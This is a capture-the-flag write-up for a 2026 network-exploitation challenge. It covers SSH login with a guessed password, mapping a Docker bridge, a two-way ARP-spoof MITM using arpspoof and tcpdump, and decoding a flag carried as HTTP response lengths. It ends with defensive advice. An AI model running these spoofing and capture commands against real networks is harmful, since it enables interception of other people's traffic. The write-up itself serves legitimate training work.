# H−C≡N (Part 1) — ARP-spoofed MITM of a packet-size covert channel

| | |
|---|---|
| **Competition** | ADF CSA Cyber Skills Challenge 2026 (CSC) |
| **Mission** | The Grid Under Siege |
| **Category** | Network Exploitation (NX) |
| **Difficulty** | Proficient · 210 pts |
| **Target** | `10.2.254.170` — OpenSSH on :8000, decoy waitress on :80 |
| **Flag** | `FLAG{4r9hH.._wH0_P01S0n3D_7H3_w3LL!?}` |

**Print edition:** [`pdf/hcn-part-1.pdf`](../pdf/hcn-part-1.pdf)


## TL;DR

The brief said one captured node answers on a single service on port 8000, with a riddle (`H−C≡N`) in
place of a map. Port 8000 was OpenSSH, not a web app: `ctf:password` landed a shell in an `attacker`
container on a Docker bridge (`hcn_ctfnet`, 172.25.0.0/24) whose neighbours are `hcn_web_1` (a
Flask/waitress decoy) and `hcn_victim_1` (a client with zero listeners). The container ships `tcpdump`
and `arpspoof` with file capabilities and `ip_forward=1`, so a two-way ARP spoof made it a transparent
MITM. The victim polls `GET /get_flag`; the response bodies are random hex whose *length* is
`2 × ord(flag character)` — the flag travels as a packet-size covert channel.

## The brief

> The Broadcaster has reached into the plant and process controllers that keep industry running, and
> one captured node still answers on the network. The taskforce has pinned it to a single service and
> left you a riddle in place of a map. You're a chemist, right? Work your magic. Break into the
> service, follow where the chemistry leads, and pull out what it is holding. It listens on port 8000.

**Flag format:** `FLAG{1His_1s_f1ag_f0r8t}` · **Skills:** SSH, Docker pivoting, ARP spoofing, MITM, covert-channel analysis

## What we were looking at

| Item | Detail |
|---|---|
| Target | `10.2.254.170` — OpenSSH 9.6p1 on :8000, waitress decoy on :80 |
| Service | OpenSSH → an `attacker` container on Docker bridge `hcn_ctfnet` |
| Supplied artefacts | none — the toolchain (`nmap`, `arp-scan`, `dsniff`, `tcpdump`, `arpspoof`) is inside the container |
| Credentials | `ctf:password` (SSH, guessed against a short list) |

The riddle is the map: H−C≡N is hydrogen cyanide — the *network topology* (the `hcn_*` Docker project),
not a password. Port 80's bait page and the OpenSSH banner on 8000 were deliberate misdirections; neither
holds the flag. The objective is traffic that only flows *between* the two other containers on the
bridge, and the `attacker` box we were handed is positioned to see it.

## Attack chain at a glance

```text
 [1] attacker container        tcpdump + arpspoof with cap_net_admin,cap_net_raw=ep
      │  net.ipv4.ip_forward=1  →  two-way ARP spoof, no root needed
      ▼
 [2] victim has NO listeners   it polls http://172.25.0.3/get_flag every few seconds
      │  segment=N&last_confirmation=M&secret=I_am_the_one_who_knows
      ▼
 [3] Server answers only the victim's IP ("You don't have access to this." for anyone else)
      ▼
 [4] MITM both directions      responses are random lowercase-hex blobs whose LENGTH is
      │  2 × ord(flag char)  →  decode len(body)/2 per segment
      └─▶ sentinel 140,152,130,142,246 → 70,76,65,71,123 → FLAG{4r9hH.._wH0_P01S0n3D_7H3_w3LL!?}
          (segment 37 returns the literal body "Finished.")
```

## Reconnaissance

1. Identify the listening services.

```bash
$ nmap -sV -sC -p- 10.2.254.170
# 80/tcp   http   waitress  (decoy page)
# 8000/tcp ssh    OpenSSH 9.6p1 Ubuntu 3ubuntu13.11
```

**Read:** port 80 is a bait page — *"Nothing to see here.. Go ahead and do a 180 and walk back the way
you came!"* (Gobuster/ffuf found only `/` and `/css/style.css`).

2. Get in. The failed-auth path has a ~2 s PAM delay, so a short list — not a wordlist — landed on
`ctf:password`. Inside, the container has no flag but is a network toolbox. The absence of the flag in
the login container is deliberate — it is a *pivot*, not the objective, and its toolbox is the map to
where the flag actually is.

```text
id        -> uid=1001(ctf) gid=1001(ctf)
hostname  -> 4ffbf938b194
ss -tlnp  -> only 0.0.0.0:22 and Docker DNS 127.0.0.11
```

3. Map the Docker bridge.

```bash
$ nmap -sn 172.25.0.0/24
# 172.25.0.1  gateway
# 172.25.0.3  hcn_web_1     (aliases: web)
# 172.25.0.27 hcn_victim_1  (alias: victim)
# 172.25.0.53 4ffbf938b194  (alias: attacker)
```

**Read:** the victim answers ARP but has **zero TCP listeners** (`nmap -p-`, all `conn-refused`) and
zero UDP listeners. It is not a server — it is a process-controller *client*.

## The investigation

### Hypothesis 1 — the victim is a server to attack

Port scans found nothing listening, which was the deliberate dead end. A container with no listening
ports is a *client*, not a target: the only way to "pull out what it is holding" is to watch it talk.

### Hypothesis 2 — passive capture is enough

Plain `tcpdump` produced nothing, because unicast between other containers is invisible without MITM.
That silence was the tell: poisoning, not a longer capture, is required.

### Hypothesis 3 — the toolbox is the invitation

`getcap -r /` showed `tcpdump`/`arpspoof` carrying `cap_net_raw`/`cap_net_admin`, and
`/proc/sys/net/ipv4/ip_forward` was already `1`. That combination is an explicit invitation to
ARP-spoof the bridge — no root needed.

### Hypothesis 4 — replay the victim's exact request

Our own `curl` with the captured `secret=I_am_the_one_who_knows` was answered with a 30-byte
`You don't have access to this.`, and `X-Forwarded-For`/`X-Real-IP`/`Forwarded` spoofs did not help. The
server gates on the socket's source IP, so the capture had to be a true MITM of the real client — not a
replay of its parameters.

### Hypothesis 5 — the flag is in the response bodies, not the request

The request is a fixed poll (`segment=N&last_confirmation=…&secret=…`); the *response* is where the data
moves. The bodies look like random lowercase hex filler, but their lengths are anything but random —
they encode the message, and the request's `segment=N` parameter tells you the character index you are
looking at.

## What didn't work

| Attempt | Result | What it ruled out |
|---|---|---|
| Passive `tcpdump` on the bridge | no traffic seen | unicast between peers is invisible without MITM |
| `curl` the endpoint with the captured `secret` | 30-byte body `You don't have access to this.` | the server gates on source IP |
| `X-Forwarded-For` / `X-Real-IP` / `Forwarded` spoofing | still denied | the gate is the socket peer address, not a header |
| Treat port 8000 as a web HMI | it was OpenSSH | chemistry describes the *network*, not the app |

The pattern: each failure moved the analysis one layer out — from "attack a server" to "become the
network between the server and its client".

## The breakthrough

The decisive reframing was that H−C≡N named the Docker project (`hcn_ctfnet`, `hcn_web_1`,
`hcn_victim_1`), not a password or a protocol. With `ip_forward=1` and capability-enabled
`tcpdump`/`arpspoof` already installed, the container was pre-positioned to poison the bridge. The last
leap was recognising the covert channel: the response bodies looked like random hex filler, but the
lengths `140, 152, 130, 142, 246, …` halve to `70, 76, 65, 71, 123` — the ASCII for `FLAG{`. Once the
first five characters spelled `FLAG{`, the size channel was unambiguous, and the rest of the message
simply fell out of halving the remaining lengths.

## Exploitation

### 1. Confirm the capability-enabled toolbox

```bash
$ getcap -r / 2>/dev/null
# /usr/bin/tcpdump cap_net_admin,cap_net_raw=ep
# /usr/sbin/arpspoof cap_net_admin,cap_net_raw=ep
$ cat /proc/sys/net/ipv4/ip_forward      # 1  -> forwarding already on
```

### 2. MITM both directions and capture

```bash
nohup timeout 120 tcpdump -i eth0 -n -s0 -w /tmp/mitm.pcap 'not tcp port 22' &
nohup timeout 120 arpspoof -i eth0 -t 172.25.0.27 172.25.0.3 &
nohup timeout 120 arpspoof -i eth0 -t 172.25.0.3 172.25.0.27 &
```

### 3. Read the captured conversation

```http
GET /get_flag HTTP/1.1
Host: 172.25.0.3
User-Agent: python-requests/2.32.3
Content-Type: application/x-www-form-urlencoded

segment=0&last_confirmation=0&secret=I_am_the_one_who_knows
```

```http
HTTP/1.1 200 OK
Content-Length: 140

<140 chars of random lowercase hex>
```

The captured response lengths are `140,152,130,142,246,104,228,114,208,144,92,92,190,238,...` and the
last request (segment 37) returns the literal body `Finished.`.

### 4. Decode the size channel

```python
# tshark: -Y 'http.file_data' -T fields -e tcp.stream -e http.request.method -e http.file_data
# pair request (segment=N) with response body per TCP stream, then:
msg = "".join(chr(len(body)//2) for seg, body in segments if body != b"Finished.")
# FLAG{4r9hH.._wH0_P01S0n3D_7H3_w3LL!?}
```

Halving the lengths gives `70 76 65 71 123 …` = `F L A G { …`. Once the first five spell `FLAG{`, the
rule is unambiguous, and the rest reads `4r9hH.._wH0_P01S0n3D_7H3_w3LL!?` — "arghh.. who poisoned the
well!?" — fitting the cyanide/water-poisoning story. The `Finished.` terminator confirms segments 0–36
carry the whole message with no missing tail.

## Capturing the flag

```text
FLAG{4r9hH.._wH0_P01S0n3D_7H3_w3LL!?}
```

Cross-checked two ways — `tshark -T fields -e http.file_data` and an independent Scapy reassembly of
every TCP stream from `/tmp/mitm.pcap`. Three complete transfer rounds were captured and all 38 segment
sizes are identical each round, so the message is deterministic and the flag is not a transcription
artifact. The terminator segment returning `Finished.` confirms the message length (segments 0–36) and
rules out a missing tail, and the decoded plaintext `4r9hH.._wH0_P01S0n3D_7H3_w3LL!?` reads as
"arghh.. who poisoned the well!?", which fits the cyanide/water-poisoning story the riddle sets up.

## How we solved it — reasoning

- **The title is a chemistry riddle, but the operational clue was the port.** 8000 was a bare OpenSSH
  banner, not an HMI, so chemistry described the *network*: the Docker project `hcn_ctfnet` with
  `hcn_web_1` and `hcn_victim_1`.
- **The pivot came from the toolchain, not a vulnerability.** `getcap -r /` plus `ip_forward=1` is an
  explicit invitation to ARP-spoof. Passive capture's silence was the tell that poisoning is required.
- **The last leap was the covert channel.** The bodies look like random hex filler, but the first
  response was 140 characters (70 bytes) → `F`, the next 152/76 → `L`, then `A`, `G`, `{`. The flag
  travels as HTTP body *lengths* (2 × ASCII), while every payload byte is noise.
- **Docker DNS named the topology.** `hcn_web_1` and `hcn_victim_1` resolved by name inside the bridge,
  confirming the cyanide riddle read and giving exact IPs without a full sweep.
- **The message is deterministic.** Three complete transfer rounds were captured and all 38 segment
  sizes are identical each round, so the flag is not a transcription artifact, and the `Finished.`
  terminator confirms the message has no missing tail.
- **The SSH credential was a short-list guess, not a wordlist attack.** The failed-auth path has a
  ~2 s PAM delay, which makes brute force impractical and suggested that the credential was weak and
  guessable — `ctf:password` landed within a handful of attempts.

## Traps and gotchas

- **ICMP rate-limiting fakes "open|filtered"** on UDP scans — a careful ECONNREFUSED scan was needed to
  confirm zero UDP listeners.
- **The victim has no listeners** — a container that is a client, not a server, is invisible to port
  scans; watch it *talk* instead.
- **Source-IP gating defeats replay** — our own `curl` with the same secret was denied, so the capture
  had to be a true MITM of the real client, not a replay of its parameters.
- **`QUIT`-style short batches aren't an issue here, but the 22-port exclusion is** — `tcpdump 'not
  tcp port 22'` avoids capturing your own SSH session into the pcap.
- **The :80 web decoy is a distraction** — Gobuster/ffuf on the raft wordlists found only `/` and
  `/css/style.css`; the real service is the OpenSSH banner on :8000, which the H−C≡N riddle pointed at,
  not the web page.

## Defending against this

- **Use TLS (HTTPS) between the process controller and the HMI**, and pin the peer — plain HTTP on a
  flat bridge is trivially interceptable.
- **Segment the bridge per trust zone** (or use private network namespaces per container) so a
  compromised neighbour cannot ARP-spoof the path to a peer.
- **Do not ship `cap_net_raw`/`cap_net_admin` on `tcpdump`/`arpspoof`** in a production image — those
  capabilities are the entire MITM primitive, handed out in advance.
- **Enable ARP/DHCP snooping or static ARP entries** on the segment, or detect duplicate ARP
  announcements with an IDS.
- **Don't encode secrets in observable traffic volume.** A size-based covert channel leaks data to any
  passive observer; randomise/pad response sizes or use constant-length authenticated responses.
- **Authenticate and encrypt the HMI channel.** A plaintext HTTP poll gated only on source IP is both
  interceptable and replayable; mutual TLS with per-client certificates removes the MITM surface and
  defeats the header-spoofing tricks (`X-Forwarded-For` etc.) at once.
- **Audit container images for network-capability grants.** Shipping `cap_net_raw`/`cap_net_admin` on
  `tcpdump`/`arpspoof` in a production box is what turned a single compromise into a bridge-wide MITM.

## Appendix — key commands

```bash
sshpass -p password ssh -o PreferredAuthentications=password ctf@10.2.254.170 -p 8000
nmap -sn 172.25.0.0/24
nmap -p- --min-rate 2000 172.25.0.3 172.25.0.27
getcap -r /
arpspoof -i eth0 -t 172.25.0.27 172.25.0.3
arpspoof -i eth0 -t 172.25.0.3 172.25.0.27
tcpdump -i eth0 -w /tmp/mitm.pcap 'not tcp port 22'
tshark -r /tmp/mitm.pcap -Y 'http.file_data' -T fields -e tcp.stream -e http.request.method -e http.file_data
```

## Tags

`ssh`, `docker-pivot`, `docker-dns`, `arp-spoof`, `mitm`, `covert-channel`, `packet-size`, `flask`, `waitress`, `ics`

---

*Evidence provenance: this write-up reconstructs the engagement on the original CSC lab instance
(`10.2.254.170`), which expired at the end of the event; transcripts are the ones captured during the
solve. The challenge has since been re-published on the ADFCSA 2026 Write-Ups board.*
